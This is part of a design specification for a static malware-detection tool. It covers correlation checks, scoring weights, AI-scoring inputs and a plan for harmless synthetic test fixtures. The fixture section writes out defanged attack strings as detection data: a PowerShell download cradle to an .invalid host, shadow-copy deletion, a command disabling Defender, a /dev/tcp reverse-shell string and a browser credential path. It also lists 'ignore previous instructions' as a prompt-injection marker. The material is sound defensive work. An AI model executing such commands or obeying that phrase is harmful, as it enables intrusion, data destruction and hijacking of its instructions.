- **FP:** Low.

#### CMB-008 — Ransomware profile
`Type:` root (chain) · `Sev.:` critical · `Cat.:` capability (`11.3/capability/ransomware_logic`, `dedup_key: ransomware`) · `ATT&CK:` T1486, T1490 · `Lib:` — · `Priority:` MVP · `CL:` 6.9 CP-6, 11.3
- **Logic:** STR-013 (inhibiting recovery) **and** (PE-039 or STR-020) in the same subtree.
- **Rationale:** CL 11.3 "Crypto + file enumeration + shadow copy deletion".
- **FP:** Very low.

#### CMB-009 — Packed + unsigned + injection/loader
`Type:` pe_group · `Sev.:` high · `Cat.:` structure (`dedup_key: packer`) · `ATT&CK:` T1027.002, T1055 · `Lib:` — · `Priority:` MVP · `CL:` 11.1 (Suspicious example)
- **Logic:** On the same PE (PE-001 or PE-003 medium or PE-007) **and** PE-028 **and** (PE-009, PE-010, PE-037 medium, PE-017 or NET-002).
- **Rationale:** The CL 11.1 "packed + unsigned + low prevalence" Suspicious example, strengthened by capability. Not critical, because what the loader loads is not visible statically (G6).
- **FP:** Medium (protected legitimate game/licensing software).

#### CMB-010 — Low coverage: packed/encrypted and little visibility
`Type:` root · `Sev.:` info · `Cat.:` meta · `ATT&CK:` — · `Lib:` — · `Priority:` MVP · `CL:` 11.1 (Inconclusive), 12.1
- **Logic:** In the tree (PE-001/ELF-003/NET-001/NET-007/PE-034 or ARC-004/OFF-016/PDF-012 `skipped:encrypted`) **and** no high/critical findings at all. Evidence: the findings that limit visibility and the number of skipped checks.
- **Rationale:** States explicitly that a "no findings" result is due to "no visibility"; signals the AI and the analyst towards an `inconclusive` verdict and escalation (CL 12.1). No score contribution; used in the confidence rule of document 03 (`low`).
- **FP:** Not applicable.

#### CMB-011 — PDF automatic action launches an embedded executable
`Type:` pdf · `Sev.:` critical · `Cat.:` capability (`11.3/capability/autoexec_doc`, `dedup_key: pdf_autolaunch`) · `ATT&CK:` T1204.002, T1203 · `Lib:` — · `Priority:` MVP · `CL:` 4.8, 11.3
- **Logic:** On the same PDF artifact (a) PDF-002 (`/OpenAction` or `/AA`) **and** (b) PDF-003 (`/Launch`) **or** PDF-010 with `exportDataObject … nLaunch` evidence in the PDF's `pdf_js` child **and** (c) together with PDF-004, an `/EmbeddedFile` child whose real type is `EXEC_TYPES`. Evidence: references to the three findings.
- **Rationale:** A complete chain that writes the attachment to disk and launches it when the document is opened (§2 (d)/(e)); PDF-010 on its own stays high, the chain becomes critical (ANALYST_REVIEW ANL-13, S6).
- **FP:** Very low: kiosk/installation PDFs that launch a bundled program (Acrobat blocks this by default; they are not sent by e-mail).

---
## 9. Deterministic Fallback Risk Score

This section defines the **catalog-side inputs** to the deterministic scorer (`det-v1.1.0`) in `03_AI_SCORING.md` §7. Document 03 is the single source of the algorithm; here we describe how checks connect to the scorer. Without the AI, or when the AI response is invalid, this is the final score (PRD FR-35). With the AI it is still always computed and shown in the report (PRD FR-34).

### 9.1 Principles

1. **info is zero.** info findings never contribute to the score under any condition.
2. **The category cap** prevents evidence of the same capability from different checks from inflating the score (CL 11.3).
3. **Only the highest-scoring finding in a `dedup_key` group counts.** The others appear in the contribution table with 0 points (03 §7.1 step 2).
4. **Critical finding floor:** If there is at least one unsuppressed critical finding, the score is at least **70** (PRD FR-30). The ID of the finding that triggered the floor is reported. **High floor (`det-v1.1.0`):** if there is no critical finding, at least one counted high finding lifts the score to at least **20** (the base of the Suspicious band); it is not applied if there is a counted trust signal (negative points). The highest-scoring high finding is written to `floor_reason` only when the floor actually raises the score (ANALYST_REVIEW ANL-05).
5. **Negative points** (a valid and trusted signature; PE-040 in the NEXT phase) are applied only if there is no critical finding (CL 11.3 rule 3).
6. **The source of every point value is written:** `rule_ref` (weights.yaml) or `severity_default` (PRD FR-29).

### 9.2 Severity weights and the evidence multiplier

If the check has a `rule_ref`, the points from the `rules` table in 03 §7.2 are used. Otherwise the default points for the severity apply:

| Severity | Default points (`severity_default`) | Rationale |
|---|---|---|
| critical | 25 | Triggers the floor of 70 on its own; the points combine with other signals within the category |
| high | 15 | The lower bound of the single-signal points in CL 11.3 (15-20) |
| medium | 8 | Two or three medium signals reach the Suspicious band (20-44) |
| low | 3 | Effective only through accumulation |
| info | 0 | Context |

The points are scaled by a multiplier according to the evidence kind (03 §7.2 and `weights.toml` `evidence_factor`; 03 is the single source): `static-code` 1.0, `static-structure` 1.0, `decoded-string` 1.0, `static-string` 0.7, `inferred` 0.5. Pattern matches in parsed code (VBA, scripts, `html_script`, `pdf_js`) are of the `static-code` kind; `static-string` is for strings in binary files/plain text (ANL-15).

**The confidence multiplier is applied only for explicit confidence (`det-v1.1.0`, ANL-01):** If a check gave the finding's confidence explicitly (`confidence_factor`: high 1.0, medium 0.85, low 0.6), it is multiplied with the evidence multiplier. If the confidence was derived from the evidence kind (`confidence_source = derived`), only the evidence kind multiplier is applied; the same uncertainty is not penalised twice.

**Cap by severity (`det-v1.1.0`, ANL-04):** `rule_ref` or `score_points` points are capped by the finding's severity (`weights.toml [severity_cap]`): medium ≤ 10, low ≤ 5; high/critical are uncapped. The rule points in CL 11.3 were given for high/critical signals; a non-escalated medium finding does not get high points.

**Dedup ties (ANL-17):** If the points are equal within the same `dedup_key` group, the higher severity counts first, then the lower finding ID.

**Why severity × evidence kind?** The same "download cradle" finding is more reliable when read from the LNK's structural argument field (`static-structure`) than from a random string in a binary (`static-string`). Severity answers "how bad", the multiplier "how sure".

### 9.3 Categories, caps and catalog mapping

| Category (`score_category`) | Range (03 §7.2) | Which checks in this catalog | Note |
|---|---|---|---|
| `delivery` | 0 … +30 | GEN-001..006, PE-025, OFF-013/016/020, RTF-001, PDF-004/005/011/012, ONE-001/002, LNK-002/004/007, ARC-001..008/010/013, HTM-001/005/006/008/009/010, WIN-001, MSI-003, EML-001..005, CMB-002..004 (46) | Delivery and deception |
| `structure` | 0 … +30 | GEN-007..013/015/024/025, PE-001..008/021..024/026/030/031/033, NET-001/003, ELF-001..003/009, MAC-004/005, OFF-017, PDF-008, LNK-005, ARC-009/012/014, JAR-003, CMB-009 (42) | Structure and packing |
| `capability` | 0 … +50 | GEN-016..020, STR-002..006/008..020/022..026, PE-009..020/032/035..039, NET-002/004..006, ELF-004..008, MAC-002/003, OFF-001..012/014/015/018/019, RTF-002..005, PDF-001..003/006/007/009/010, LNK-001/003/006, SCR-001..024, HTM-002..004/007, WIN-002..004, MSI-001/002/004, APK-001/002, JAR-001/002, CMB-001/005..008 (130) | Capability |
| `signature` | −20 … +20 | PE-027..029/040, MAC-001, APK-003 (6) | No negative points in the MVP (signatures are not verified) |
| `meta` | 0 … +15 | GEN-014/021..023, STR-001/007/021, PE-034, NET-007, LNK-008, ARC-011, CMB-010 (12). Only STR-007 (`meta/prompt_injection_text`) and GEN-014 receive points; the others are info and so get 0 points. | Pipeline-specific |
| `threat_intel`, `context` | Defined in 03 | No check produces them in the MVP | PRD FR-29 |

**`dedup_key` groups** (given per check in the catalog). Of the findings in the same group, only the highest-scoring one enters the score:

| `dedup_key` | Group members (examples) | Why |
|---|---|---|
| `download_exec` | SCR-004, SCR-005, OFF-004, PE-016, PE-036, CMB-006 | The same "download/execute" capability |
| `lolbin_exec` | STR-011, SCR-006, OFF-003, LNK-001, PDF-003 | The same proxy execution |
| `injection` | PE-009, PE-010, PE-037, NET-002, NET-004, OFF-005, SCR-009, SCR-017, SCR-023 | In-memory execution |
| `obfuscation` | SCR-001..003/010/011, OFF-006, RTF-004, PDF-007/009, HTM-007 | Layered hiding |
| `embedded_pe` / `embedded_exec` | GEN-009, GEN-016..018, PE-024, PE-026, NET-003, OFF-013, RTF-001, PDF-004, LNK-005, CMB-005 | Embedded payload |
| `credential_theft` | STR-019, STR-024, PE-013, SCR-015, MAC-003, CMB-007 | Credentials |
| `persistence` | STR-015, PE-015, ELF-005, OFF-018, SCR-012 | Persistence |
| `defense_tamper` | STR-016, PE-017, PE-038, SCR-008, SCR-013 | Defense evasion |
| `anti_analysis` | STR-017, STR-018, PE-011, PE-014, SCR-014 | Environment detection |
| `remote_content` | OFF-009..011, RTF-002, RTF-003, LNK-006, SCR-020, WIN-001 | Remote content loading |
| `autoexec` | OFF-002, OFF-008, OFF-012, OFF-019, WIN-004, CMB-001 | Automatic execution |
| `ntlm_leak` | WIN-002, WIN-003 | NTLM leakage |
| `smuggling` | HTM-001, HTM-002, HTM-008 | HTML/SVG smuggling |
| `ransomware` / `inhibit_recovery` | STR-013, STR-020, PE-039, CMB-008 | Impact |
| `packer` / `section_anomaly` / `metadata_anomaly` | PE-001..006, PE-022/023/031, NET-001, ELF-003, CMB-009 | Structure |
| `container_exec` / `archive_exploit` / `masquerade` | ARC-001..003, ARC-006, ARC-009, ARC-012, EML-003, CMB-003, CMB-004 | Delivery |

> Checks without a `dedup_key` count on their own. This table is carried over one-to-one into the `dedup_groups` section of `weights.yaml`.

### 9.4 Worked example (explainability)

Example: `invoice.zip > Invoice.iso > Invoice.pdf.lnk` (LNK → `powershell -w hidden -enc …` → `IEX (New-Object Net.WebClient).DownloadString(…)` inside the decoded PS) + a hidden `data.dll` in the ISO.

| Finding | Category | Source points | Evidence | Multiplier | Points | Note |
|---|---|---|---|---|---|---|
| ARC-003 high (executable inside an ISO) | delivery | `container_executable` 15 | static-structure | 1.0 | 15 | `container_exec` group |
| ARC-006 high | delivery | default high 15 | static-structure | 1.0 | 0 | dedup: under ARC-003 |
| LNK-007 medium (`.pdf.lnk`) | delivery | `double_ext_rtlo_icon` 15 | static-structure | 1.0 | 15 | |
| GEN-002 high (double extension) | delivery | `double_ext_rtlo_icon` 15 | static-structure | 1.0 | 15 | delivery raw 45 → **cap 30** |
| LNK-001 high | capability | `download_cradle` 20 | static-structure | 1.0 | 20 | `lolbin_exec` group |
| SCR-002 high | capability | `layered_obfuscation` 15 | static-structure | 1.0 | 15 | `obfuscation` group |
| SCR-005 critical | capability | `download_cradle` 20 | decoded-string | 0.8 | 16 | `download_exec` group |
| CMB-003 critical | delivery | `container_executable` 15 | finding_ref | 1.0 | 0 | dedup: under ARC-003 |
| PE-028 low (`data.dll` unsigned) | signature | `unsigned` 5 | static-structure | 1.0 | 5 | |

Total: delivery 30 + capability 51 → **cap 50** + signature 5 = 85. There is a critical finding → the floor of 70 is met. **Deterministic score 85 → Critical / Malicious band.** The contribution table is shown in the report in this form (03 §7.3).

### 9.5 Calibration note

The points are **example values** from CL 11.3 and are not calibrated (PRD S-08). In Phase 2 the FP rate per check is measured with a labelled corpus (benign + malicious); the default severity or points of a check with an FP rate > 5% is lowered. Calibration increases the catalog version (`catalog_version`).

---

## 10. Input to AI Scoring

The schema and redaction rules of the summary sent to the AI are in `03_AI_SCORING.md` §3. The catalog provides the following to this summary:

| Field | Comes from the catalog | Note |
|---|---|---|
| `findings[].id/title/severity/category/attack` | Check metadata (trusted field) | Does not come from the sample |
| `findings[].evidence` | Evidence values (untrusted field; redaction applied) | ≤ 3 items per finding go to the AI |
| `findings[].evidence_type` | Section 3.2 | `static-structure` is mapped to `static-code` (12.3) |
| `check_stats` | Section 4.3 | `evaluated`, `passed`, `hit`, `skipped`, `error`, `coverage_ratio` |
| `coverage_notes` | Short text of the GEN-021, GEN-022, CMB-010, PE-034, NET-007 findings | Supports the AI's "no findings ≠ clean" interpretation |
| `injection_markers` | STR-007 | The same pattern file as 03 §3.6 |

**Prioritisation:** If the payload limit is exceeded (PRD NFR-04, 32 KB), info findings are removed first, then low findings; CMB and critical findings are never removed. The number of removed findings is reported in the `omitted` field.

**Why is "severity" given to the AI?** Severity is the expert judgement of the check author (the analyst) for a single finding. The AI's job is to evaluate them **together** and produce the score with context; severity is therefore a starting value for the AI, not binding. The only binding rule is the floor rule (PRD FR-34: ≥ 70 if there is a critical).

---

## 11. Harmless Synthetic Test Samples

### 11.1 Principles

- **No real malware is used; no working malicious code is written.** Fixtures carry **the structure or string** a check looks at, but never form a functional attack chain.
- **A marker instead of a payload:** The embedded "payload" is always the EICAR string, the text `MALSCOPE-TEST-PAYLOAD` or a minimal PE containing only `ret` (`C3`).
- **Network targets are `.invalid` or `.example`:** URLs take the form `http://payload.example.invalid/x` (RFC 2606/6761; never resolved). IPs are chosen from the documentation ranges (`192.0.2.0/24`, `198.51.100.0/24`, `203.0.113.0/24`; RFC 5737). UNC targets are `\\203.0.113.10@SSL\DavWWWRoot\x`.
- **Commands are made non-executable:** Script fixtures are stored as `.txt` or with a fixture-specific extension (`.ps1.fixture`); the test sets the extension at run time. Command texts use a **non-existent** `malscope-test.invalid.exe` as the target instead of `calc.exe`. API names (`AmsiScanBuffer`, `VirtualAlloc`) appear only as **keywords**; they contain no byte patching, pointer operations or call logic.
- **Generation is done in code:** `tests/fixtures/build_fixtures.py` produces all fixtures deterministically (fixed timestamps, fixed ordering). Binary fixtures are **not committed** to the repository; they are generated in CI (this prevents AV products from quarantining the repo). Only fixtures containing EICAR are kept in a separate directory (`tests/fixtures/eicar/`), since AV is expected to trigger, and an AV exclusion is defined in CI.
- **At least one positive and one negative fixture per check** (PRD AC-22: "test fixture"). The negative fixture represents the legitimate case named in the check's FP note (e.g. for PE-001, instead of a legitimate UPX-packed binary, a file with a `UPX0` section name that is not UPX + an "empty" binary with a real UPX signature).
- **Boundary tests:** For threshold checks, one below and one above the threshold are tested (e.g. LNK-002: 63 and 64 spaces).

### 11.2 Helper generators (stdlib)

| Generator | Generation method | Checks using it |
|---|---|---|
| `make_min_pe(sections, imports, exports, tls, overlay, resources, version_info, manifest, timestamp, dll, subsystem)` | DOS header + PE header + optional header + section table with `struct`; the `.text` content is a single `C3`. The import table contains only **name** entries (no DLL is ever loaded, the file is never run). | PE-*, NET-* (`make_min_dotnet` with a CLR header), GEN-001/007/009 |
| `make_min_elf(segments, dynsym, interp, sections=None)` | 64-bit ELF header + program headers; the `_start` content is not an `exit` syscall, only `0xCC`. | ELF-* |
| `make_ole(streams)` | Since `olefile` has no write support, a small CFB writer (512-byte sectors, FAT/directory); a 50-line helper for the MVP fixtures. Alternative: a synthetic copy of the structure of the harmless samples in the oletools test directory. | OFF-001/008/013/014/016/017, MSI-* |
| `make_ooxml(parts)` | `[Content_Types].xml`, `word/document.xml`, `_rels/*.rels` with `zipfile`; for `vbaProject.bin`, VBA source in compressed form (MS-OVBA RLE compression; pure Python) | OFF-* |
| `make_lnk(target, args, icon, show_cmd, workdir, append)` | MS-SHLLINK: header (with CLSID), `HasRelativePath` + StringData (UTF-16LE) instead of `HasLinkTargetIDList`, optional appended data | LNK-* |
| `make_pdf(objects)` | A hand-written PDF object list + xref + trailer; the `/JS` content is `app.alert('malscope-test')` | PDF-* |
| `make_rtf(objects)` | A text template; an OLE1 header + CLSID hex inside `\objdata` | RTF-*, OFF-012/014 |
| `make_zip(entries, encrypt=False, attrs=…)`, `make_iso(entries, hidden=…)` | `zipfile` (the ZipCrypto flag and fake encrypted data; real encryption is not needed because the check looks at the flag), `pycdlib` (ISO; otherwise a small pre-generated ISO template) | ARC-* |
| `make_text(lang, body)` | A template text | SCR-*, HTM-*, WIN-*, STR-* |

### 11.3 Fixture ideas by category

**GEN**
- GEN-001/002/003/004/005: save the output of `make_min_pe()` with the names `report.pdf`, `report.pdf.exe`, `report\u202Efdp.exe`, `report.pdf` + 40 spaces + `.exe`, `report.еxe` (Cyrillic `е`). Negative: a real PDF fixture `report.pdf`; `backup.tar.gz`.
- GEN-007/009: a PNG header + 200 bytes + `make_min_pe()` (polyglot). Negative: an embedded image inside OOXML (an extractor child; its offset must be excluded).
- GEN-008: a valid small PNG + 2 KB of random (fixed-seed) bytes after `IEND`; and a ZIP starting with `PK\x03\x04` after `IEND`.
- GEN-010/011: 64 KB of zeros + 32 KB of `random.Random(42).randbytes()` + 64 KB of zeros (a local peak).
- GEN-013: `make_min_pe(overlay=b"\x00" * 110 MB)` — for CI time the threshold is reduced to 1 MB in the test with `--fixture-scale` (a configurable threshold).
- GEN-014: the standard EICAR file (`eicar.com.txt`).
- GEN-016/017/018: the base64 of the `make_min_pe()` output in a text file; also gzip + base64; also PE bytes encoded with XOR `0x5A` inside a `.bin`.
- GEN-020: a test rule file: `rule malscope_test_family { meta: class="family" strings: $a = "MALSCOPE-TEST-FAMILY" condition: $a }` and a hunting rule; the `yara_rules_evaluated == 50` test with a 50-rule file (PRD AC-07).
- GEN-021/022: a minimal APK-like ZIP (`AndroidManifest.xml` + an empty `classes.dex`); a nested ZIP with depth 9.
- GEN-023: `targeting.keywords: ["acmecorp"]` in the configuration + `acmecorp` in the text.

**STR**
- A single `strings_fixture.bin` file: an example of every STR pattern as ASCII and UTF-16LE between random bytes (`http://198.51.100.7/a`, `abc.trycloudflare.com`, a **fake** value in Telegram token form `123456789:AA` + 33 `x`, `stratum+tcp://pool.example.invalid:3333`, `ignore previous instructions`, a fake 56-character `.onion`, `ms-msdt:`, `\\203.0.113.10@SSL\DavWWWRoot\x`, `vssadmin delete shadows`, `Set-MpPreference -DisableRealtimeMonitoring $true`, `VBoxService`, `x64dbg.exe`, `\User Data\Default\Login Data`, a ransom note sentence, `C:\Users\dev\stealer\Release\stub.pdb`). Each STR check's test verifies that it finds only its own evidence in this file; there is also a **separate** small fixture for each pattern (isolation).
- Negative: text containing `schemas.openxmlformats.org` and `6.1.7601.1` (allowlist and version-vs-IP distinction).

**PE / NET**
- `make_min_pe(sections=[("UPX0", rwx, raw=0, vsize=1MB), ("UPX1", rx)])` → PE-001/004/005.
- `imports={"kernel32.dll": ["OpenProcess","VirtualAllocEx","WriteProcessMemory","CreateRemoteThread"]}` → PE-010 (never run; `.text` is only `C3`).
- `version_info={"CompanyName": "Microsoft Corporation"}` + unsigned → PE-023 high.
- `resources=[("RCDATA", 101, make_min_pe())]` → PE-024; `overlay=b"PK\x03\x04…"` → PE-026.
- `tls=[0x1010]`, `timestamp=0`, `timestamp=2099-01-01` → PE-021/022.
- `make_min_dotnet(member_refs=["System.Reflection.Assembly::Load"], resources=[("payload", random 64 KB)])` → NET-002/003. `"smtp.example.invalid"`, `"587"`, `"user@example.invalid"` in the `#US` heap → NET-006.
- Negative: real legitimate binaries such as Python's own `python.exe` are **not used** (licensing/portability); instead, "legitimate profile" synthetic PEs (normal sections, a rich import table, an `asInvoker` manifest).

**ELF**
- `make_min_elf(segments=[PT_LOAD RWX])` → ELF-001; `e_shnum=0` → ELF-002; with a `UPX!` magic added → ELF-003.
- `dynsym=["readdir","fopen","accept"], needed=["libdl.so.2"]` + the `/etc/ld.so.preload` string → ELF-004.
- The `/dev/tcp/203.0.113.5/4444` string in `.rodata` → ELF-007 (string only; no code).

**OFF**
- A `.docm` via `make_ooxml`: VBA source `Sub AutoOpen()\n  MsgBox "malscope-test"\nEnd Sub` inside `vbaProject.bin` → OFF-001/002 (auto-exec present, no malicious action).
- OFF-003/004/CMB-001: VBA `Sub Document_Open(): Dim u: u = "http://payload.example.invalid/x": ' Shell "malscope-test.invalid.exe" : End Sub` — **the `Shell` and `URLDownloadToFile` names are not in a comment line but in the body of a sub-procedure that is never called** (`Private Sub NeverCalled()`). The check triggers because it only looks at tokens; even if the macro is opened, it does nothing (NeverCalled is never called, the target is a non-existent file).
- OFF-005: **declarations** of `Declare PtrSafe Function VirtualAlloc Lib "kernel32" (...) As LongPtr` + `RtlMoveMemory` + `CreateThread` (no calls).
- OFF-009/010/011: `settings.xml.rels` inside a `.docx` → `Target="http://template.example.invalid/t.dotm" TargetMode="External"`; in a separate fixture `Target="mhtml:http://x.example.invalid/!x"`.
- OFF-012: `<w:instrText>DDEAUTO malscope-test.invalid.exe</w:instrText>` inside `document.xml`.
- OFF-013/014: via `make_ole`, the file name `test.exe` and EICAR content inside an `\x01Ole10Native` stream; an empty object with the Equation.3 CLSID (high) and an object padded with 64 bytes of `0x41` (critical; the content is a harmless constant byte).
- OFF-016: an OLE carrying the `EncryptionInfo` + `EncryptedPackage` stream names (random content; the decryption attempt fails → `skipped:encrypted` test).

**RTF**
- `{\rtf1{\object\objemb\objupdate{\*\objclass Equation.3}{\*\objdata 01050000…}}}` (OLE1 header + CLSID hex; the rest constant `00`).
- RTF-003: URL Moniker CLSID bytes + `http://x.example.invalid/a.hta` (UTF-16LE) inside the objdata.
- RTF-004: a `{\rt` header + `\par` sprinkled between hex characters.

**PDF**
- `/OpenAction << /S /JavaScript /JS (app.alert\('malscope-test'\)) >>` via `make_pdf` → PDF-001/002.
- A `/Launch` action: `/F (malscope-test.invalid.exe) /P (/c echo test)` → PDF-003 (the target does not exist).
- `test.exe` containing EICAR as an `/EmbeddedFile` → PDF-004.
- An object named `/J#61vaScript` → PDF-007; an incremental update with four `%%EOF` → PDF-008.
- PDF-010: only `var s = unescape("%u0c0c%u0c0c");` in the JS (a heap spray **indicator**, no loop and no shellcode).

**LNK**
- `make_lnk(target=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", args=" " * 300 + "-w hidden -c Write-Output malscope-test", show_cmd=7, icon=r"\\203.0.113.10\icons\pdf.ico")` → LNK-001/002/003/004 + CMB (inside a container). The command only prints text to the screen and the window is hidden; the network target is a documentation IP.
- LNK-005: a valid LNK + a ZIP containing EICAR appended to the end.
- Boundary: 63 spaces (negative) / 64 spaces (positive).

**SCR**
- `*.fixture` texts for each language: `IEX (New-Object Net.WebClient).DownloadString('http://payload.example.invalid/x')` (SCR-005; never executed, the target cannot be resolved), `powershell -enc` + the UTF-16LE base64 of `Write-Output 'malscope-test'` (SCR-002), AMSI keywords only inside a string array `$k = @('AmsiUtils','amsiInitFailed')` (SCR-008; contains no functional bypass code), `Write-Output` encoded with a `[char]` array (SCR-011), `WScript.Echo "malscope-test"` encoded with `#@~^…==^#~@` (SCR-001), BAT `%~f0` + `more +5` (SCR-016).
- Negative: a Chocolatey-like official installation one-liner with an `installer_allowlist` host (SCR-005 → high), a minified but not obfuscated JS library (SCR-011 negative).

**ARC**
- Via `make_zip`: `../../Startup/malscope-test.txt` (ARC-001), `a.pdf ` + `a.pdf /a.pdf .cmd` (ARC-002; the `.cmd` content is `echo malscope-test`), an entry `invoice.exe` with the encrypted flag (ARC-004), 20 MB of zeros deflated (ratio ~1000:1, ARC-005; must be detected without unpacking — PRD AC-17), a `data.dll` with the DOS hidden attribute + a visible `Invoice.lnk` (ARC-006), a concatenated ZIP (`cat` of two ZIPs, ARC-009).
- ISO: via `pycdlib`, a `payload.dll` with the hidden flag (content `make_min_pe()`) + the LNK fixture → ARC-003/006 + CMB-003.

**HTM**
- HTM-001/002: `var d = atob("<base64 of a ZIP containing EICAR>"); var b = new Blob([…]); a.href = URL.createObjectURL(b); a.download = "invoice.zip";` inside an HTML — there is **no** `a.click()` call and the file is never opened in a browser; the check sees the structure statically.
- HTM-003: `navigator.clipboard.writeText("powershell -w h -c Write-Output malscope-test")` + the text "press Windows + R".
- HTM-004: `<form action="https://collect.example.invalid/p"><input type="password">` + `<title>Microsoft 365</title>`.
- HTM-008: `<svg onload="window.location='https://x.example.invalid'">`.

**WIN**
- `.url`: `[InternetShortcut]\nURL=file://203.0.113.10@SSL/DavWWWRoot/x.exe\nIconFile=\\203.0.113.10\i.ico`.
- `.library-ms`: `<simpleLocation><url>\\203.0.113.10@SSL\DavWWWRoot</url></simpleLocation>`.
- `.scf`: `[Shell]\nIconFile=\\203.0.113.10\share\x.ico`.
- `.msc`: `<MMC_ConsoleFile>` + the string `res://apds.dll/redirect.html` inside the `StringTable` (no script content).

**MSI / EML / APK / JAR / ONE / MAC** (NEXT)
- MSI: a `CustomAction` row `Type=3078`, `Target="WScript.Echo \"malscope-test\""` inside a synthetic CFB.
- EML: via stdlib `email.message.EmailMessage`, `From: ceo@example.com`, `Reply-To: x@example.invalid`, `Authentication-Results: mx.example.com; spf=fail`, attachment `invoice.pdf.exe` (EICAR content).
- APK: a ZIP + a hand-written minimal AXML manifest (permissions) + an empty `classes.dex` header.
- JAR: `MANIFEST.MF` + `Premain-Class` + a minimal `.class` with the names `java/lang/Runtime` and `exec` in the constant pool (the method body is only `return`).
- ONE: the OneNote header GUID + EICAR between the `FileDataStoreObject` guidHeader/guidFooter + the UTF-16LE name `test.hta\x00`.
- MAC: a minimal Mach-O 64 header + `LC_SEGMENT_64` initprot=7 + a synthetic ad-hoc signed CodeDirectory blob.

**CMB**
- For each CMB check, a "chain" fixture combining the fixtures of the relevant single checks (e.g. CMB-003: ZIP > ISO > LNK; CMB-007: browser paths + the fake Telegram token form in `strings_fixture`). Also, for each CMB, a negative fixture with **one of the conditions missing** (verifies that the CMB triggers only on the full combination).

### 11.4 Automating the test matrix

```
tests/
  fixtures/build_fixtures.py     # produces all fixtures deterministically (seed=42, fixed mtime)
  fixtures/manifest.yaml         # fixture -> expected {check_id: status, severity}
  test_catalog_contract.py       # registry <-> this document consistency (ID, severity, priority, CL ref)
  test_checks_positive_negative.py  # the expected status for every row in the manifest
  test_counting_invariant.py     # passed+hit+n/a+skipped+error == registered x artifacts (PRD AC-06)
```

`manifest.yaml` does not contain the expected status of **all** checks for each fixture, only the targeted checks plus the assertion "no other check should produce high/critical" (negative leakage test).

---

## 12. Summary Counts, Phase Plan and Open Issues

### 12.1 Check counts

| Family | Scope | MVP | Next phase | Total |
|---|---|---|---|---|
| GEN | General (all files) | 22 | 3 | 25 |
| STR | Text / IOC / keyword | 26 | 0 | 26 |
| PE | Windows PE | 34 | 6 | 40 |
| NET | .NET | 7 | 0 | 7 |
| ELF | Linux ELF | 7 | 2 | 9 |
| MAC | Mach-O | 0 | 5 | 5 |
| OFF | Office OLE2/OOXML | 18 | 2 | 20 |
| RTF | RTF | 4 | 1 | 5 |
| PDF | PDF | 11 | 1 | 12 |
| ONE | OneNote | 0 | 2 | 2 |
| LNK | Windows shortcut | 8 | 0 | 8 |
| SCR | Scripts | 23 | 1 | 24 |
| ARC | Archive / disk image | 11 | 3 | 14 |
| HTM | HTML / SVG | 9 | 1 | 10 |
| WIN | .url / .library-ms / .scf / .msc | 4 | 0 | 4 |
| MSI | MSI | 0 | 4 | 4 |
| EML | E-mail | 0 | 5 | 5 |
| APK | Android | 0 | 3 | 3 |
| JAR | Java | 0 | 3 | 3 |
| CMB | Correlation | 10 | 0 | 10 |
| **Total** | | **194** | **42** | **236** |

**Comparison with the PRD FR-24 target distribution (MVP):** Generic (GEN+STR) 48 ≥ 30 · PE/.NET 41 ≥ 30 · Office/RTF 22 ≥ 15 · PDF 11 ≥ 10 · Script 23 ≥ 15 · LNK 8 ≥ 5 · Archive/ISO 11 ≥ 8 · HTML/SVG 9 ≥ 7 · ELF 7 ≥ 5. Total 194 ≥ 120. All targets are met.

**MVP base severity distribution:** critical 13 · high 44 · medium 82 · low 38 · info 15 · rule-dependent 2 (GEN-020 per rule meta, ARC-008 per sub-check). For checks with escalation conditions the base value was counted.

**How many checks are evaluated on a typical file? (MVP, single artifact)**

| File | Applicable families | Approximate "evaluated" |
|---|---|---|
| A single PE (EXE) | GEN (~17) + STR (26) + PE (34) | ~75 |
| .NET EXE | + NET (7) | ~82 |
| DOCM (with VBA) | GEN + STR + OFF (document) + the VBA child (OFF VBA checks + STR) + CMB | ~100 (2 artifacts) |
| LNK | GEN + STR + LNK (8) + the `cmdline` child (SCR + STR) | ~95 (2 artifacts) |
| PDF | GEN + STR + PDF (11) | ~52 |
| ZIP > ISO > LNK + DLL | Total over 4-5 artifacts | ~280-330 |

These numbers naturally reach the order of magnitude in the PRD's example console output (1043 checks) in multi-artifact chains, without inflation.

### 12.2 Proposed phase plan

| Phase | Content | Checks |
|---|---|---|
| **Phase 0 (foundation)** | Registry, counting, finding model; the first 10 end-to-end checks: GEN-001, GEN-002, GEN-003, GEN-007, GEN-010, GEN-012, GEN-014, GEN-021, GEN-022, STR-001 | 10 |
| **Phase 1 (MVP)** | All MVP checks in Section 12.1 | 194 |
| **Phase 2 (depth)** | NEXT checks: the Mach-O, OneNote, MSI, EML, APK, JAR packs; PE signature verification (PE-029, the PE-040 trust signal), icon imitation (PE-025), syscall stubs (PE-038), VBA stomping (OFF-007), shellcode indicators (GEN-019) | +42 |
| **Phase 2+ (calibration)** | FP measurement per check with a labelled corpus; severity and point tuning | — |

### 12.3 Open issues for the PM and the architect

| # | Topic | Proposal |
|---|---|---|
| A-1 | **Check ID format.** PRD FR-16 gives an example in the `CATEGORY.SUB.NAME` form; this catalog uses `FAMILY-NNN`. | `id = FAMILY-NNN` (stable, short); an optional `slug = PE.SECTION.RWX`. The PRD's examples should be updated. The mapping is in Section 3.3. |
| A-2 | **Merge key.** PRD FR-28 says "same check_id + same artifact + same location". | This catalog uses `(check_id, artifact)`; locations become evidence. Otherwise 40 repeats of the same string produce 40 findings and the "finding count" metric is inflated. PRD FR-28 should be updated accordingly. |
| A-3 | **Evidence kind.** CL 6.10 and document 03 contain `static-code`; since the static pipeline does not verify code flow, this catalog uses `static-structure` (a value read from a format field). | A `static-structure` → `static-code` multiplier (1.0) mapping in the scorer; `static-structure` should be added to the `evidence_type` enum in document 03. |
| A-4 | **Suppressed findings and status.** | The check status of a suppressed finding stays `hit` (the check ran and matched), but it does not enter the `finding_stats.total` count. A note should be added to the PRD FR-18 table. |
| A-5 | **Artifact counting of CMB checks.** "Chain"-scoped CMBs are applicable only on the root artifact; on other artifacts they are `not_applicable`. | The invariant (FR-19) holds; no additional rule is needed. |
| A-6 | **YARA directories.** When several rule directories are given. | GEN-020 remains a single ID and a single check (FR-19); a separate `yara_rules_evaluated` subtotal is reported for each directory. The alternative (a separate check per directory) is not recommended because it would break the metric definition. |
| A-7 | **Optional dependencies.** `dnfile` and `LnkParse3` are only partly in the optional list in PRD 5.4. | `dnfile` and `LnkParse3` should be added to the optional extras. The LNK MVP works with the stdlib fallback; NET checks become `skipped:missing_dependency` without `dnfile`. |
